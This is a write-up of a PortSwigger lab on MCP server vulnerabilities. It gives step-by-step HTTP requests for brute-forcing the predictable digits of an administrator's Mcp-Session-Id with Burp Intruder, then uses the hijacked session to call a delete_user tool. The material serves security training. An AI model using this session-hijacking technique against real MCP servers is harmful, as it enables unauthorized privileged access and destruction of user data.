# Lab: MCP Session ID Used for Authentication

**Category:** MCP (Model Context Protocol) Server Vulnerabilities
**Difficulty:** Expert
**Lab link:** https://portswigger.net/web-security/mcp/lab-mcp-session-id-used-for-authentication

## Overview

After a successful `initialize` call, this MCP server issues a session
identifier via an `Mcp-Session-Id` response header. The server then
treats possession of that session ID — on its own, with no
`Authorization` header required — as sufficient proof of identity for
later requests. Because the session ID itself is only partially random
(a predictable final segment), an attacker can brute-force the
administrator's session ID and hijack their MCP session entirely,
without ever needing their API key.

## Vulnerability Point Identified

- **Transport:** JSON-RPC 2.0 over HTTP POST to `/mcp`, with session
  state tracked via the `Mcp-Session-Id` header


1. Log in with the provided credentials and copy your API key.

2. Send an authenticated `initialize` request to `/mcp`:
   ```
   POST /mcp HTTP/1.1
   Host: YOUR-LAB-ID.web-security-academy.net
   Content-Type: application/json
   Authorization: Bearer YOUR_API_KEY

   {"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-03-26","capabilities":{},"clientInfo":{"name":"Burp","version":"1.0.0"}}}
   ```
   Inspect the response headers and copy the `Mcp-Session-Id` value the
   server issues.

![alt text](screenshots/5.1.png)

3. Confirm the session ID alone is trusted: send a follow-up `tools/list`
   request that includes only the `Mcp-Session-Id` header, **omitting**
   the `Authorization` header entirely, and observe the request still
   succeeds.
   ```
   POST /mcp HTTP/1.1
   Host: YOUR-LAB-ID.web-security-academy.net
   Content-Type: application/json
   Mcp-Session-Id: YOUR_SESSION_ID

   {"jsonrpc":"2.0","id":2,"method":"tools/list"}
   ```

4. Examine the structure of your own session ID and identify the
   predictable portion — in this lab, the final four digits.

5. Send a `tools/list` request (using only the `Mcp-Session-Id` header,
   with the fixed prefix and the final four digits as a payload
   position) to Burp's **Intruder**

6. Identify the specific response whose `tools/list` result includes the
   privileged `delete_user` tool, confirming you've found the
   administrator's active session ID. Copy that full session ID value.

![alt text](screenshots/5.2.png)

8. Send a `tools/call` request using the hijacked administrator session
   ID (still with no `Authorization` header needed):
   ```
   POST /mcp HTTP/1.1
   Host: YOUR-LAB-ID.web-security-academy.net
   Content-Type: application/json
   Mcp-Session-Id: ADMINISTRATOR_SESSION_ID

   {"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"delete_user","arguments":{"username":"carlos"}}}
   ```

![alt text](screenshots/5.3.png)

## Result

The lab is solved once `carlos` is deleted using the brute-forced
administrator session ID. PortSwigger marks the lab as **Solved**.

![alt text](screenshots/5.4.png)

## Key Concepts

- **A session identifier is not an authentication credential on its
  own:** Session IDs exist to track state across a sequence of requests
  — they should never substitute for actually re-validating who the
  caller is, especially for sensitive or privileged operations.
